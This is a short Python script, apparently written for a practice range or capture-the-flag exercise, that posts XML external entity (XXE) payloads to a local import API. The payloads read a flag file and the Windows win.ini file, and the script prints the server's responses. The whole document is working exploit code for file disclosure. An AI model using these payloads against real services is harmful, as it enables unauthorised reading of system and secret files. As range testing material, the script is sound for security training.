import urllib.request, urllib.error, json

def post(xml):
    body = json.dumps({"xml": xml}).encode()
    req = urllib.request.Request("http://127.0.0.1:8890/api/import", data=body,
                                 headers={"Content-Type":"application/json"}, method="POST")
    try:
        r = urllib.request.urlopen(req, timeout=10)
        return r.status, r.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8','replace')

# 1) read the range secret file (contains decoy FLAG) -> should trigger real flag issuance
xml = '<!DOCTYPE x [<!ENTITY e SYSTEM "file:///D:/Artex/tools/range/files/secret/flag.txt">]><x>&e;</x>'
print("== file://flag.txt ==")
print(post(xml))
# 2) /etc/passwd-equivalent roundtrip
xml2 = '<!DOCTYPE x [<!ENTITY e SYSTEM "file:///C:/Windows/win.ini">]><x>&e;</x>'
print("== file://win.ini ==")
print(post(xml2)[0])
